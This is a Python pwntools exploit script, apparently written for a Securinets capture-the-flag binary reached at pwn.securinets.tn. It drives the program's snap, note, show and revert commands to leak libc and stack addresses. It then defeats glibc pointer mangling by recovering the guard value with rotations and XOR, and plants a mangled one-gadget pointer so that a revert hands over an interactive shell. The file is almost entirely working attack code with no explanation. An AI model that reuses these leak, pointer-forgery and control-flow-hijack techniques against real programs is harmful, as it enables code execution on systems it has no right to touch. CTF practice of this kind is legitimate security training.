from pwn import*
context.arch="amd64"
import shutil
context.terminal = [shutil.which('kitty'), 'sh', '-c']
b="./main"
l = libc = ELF("./libc.so.6")
elf = e = context.binary = ELF(b)
DEBUG=0 # 0 remote , 1 local , 2 local + gdb
nc="nc pwn.securinets.tn 9003"
r=nc.split(" ")
if DEBUG==1:
    p=process(b)
elif DEBUG==2:
    p=gdb.debug(b,""" 
    b* 0x40153a
    c
    vmmap
    """)
else:
    p=remote(r[1],int(r[2]),ssl=False)


def ror64(value: int, shift: int) -> int:
    """Rotate right a 64‑bit integer."""
    shift &= 63                     # keep shift in 0‑63
    mask = (1 << 64) - 1            # 0xFFFFFFFFFFFFFFFF
    return ((value >> shift) | (value << (64 - shift))) & mask
def rol64(value: int, shift: int) -> int:
    """Rotate left a 64‑bit integer."""
    shift &= 63                # shift mod 64
    mask = (1 << 64) - 1       # 0xFFFFFFFFFFFFFFFF
    return ((value << shift) | (value >> (64 - shift))) & mask

 
sla = p.sendlineafter
sl = p.sendline
s = p.send
r = p.recv
rl = p.recvline
ru = p.recvuntil


def snap(id):
    sla(b"> ",b"snap " + str(id).encode())


def revert(id):
    sla(b"> ",b"revert " + str(id).encode())

def show(id):
    sla(b"> ",b"show " + str(id).encode())

def note(id,txt):
    sla(b"> ",b"note " + str(id).encode())
    sla(b"note: ",txt)

snap(0)

note(4,b"a"*(8+8+8+8+8))

show(4)
p.recvline()


leak = b"\x00" + p.recvline()[:-1]
print(leak)
leak = u64(leak.ljust(8,b"\x00"))
print(hex(leak))

l.address = leak - 0x256000
print(hex(l.address))



oneg = l.address + 0xef4ce



snap(0)


show(4)
leak = p.recvline()[:-1]
print(leak)
leak = u64(leak.ljust(8,b"\x00")) - 0x1b8
print(hex(leak))

sla(b"> ",b"snap 2 !"+p64(oneg))



p.sendline(b"note 4")
p.recvuntil(b"note: ")
p.send(b"a"*8*7)
show(4)
leak = p.recvline()[56:]
leak = leak[:-1]

leak = u64(leak.ljust(8,b"\x00"))
print(hex(leak))

leak = ror64(leak,0x11)

fs = leak ^ 0x4013c6

print(hex(fs))

snap(0)
onegm = oneg ^fs


onegm = rol64(onegm,0x11)
print("onega : " + hex(oneg))
bss = 0x404a00
bssm = bss ^fs
bssm = rol64(bssm,0x11)
note(4,p64(0)+p64(bssm)+b"\x00"*(8*4)+p64(bssm)+p64(onegm))

revert(0)


p.interactive()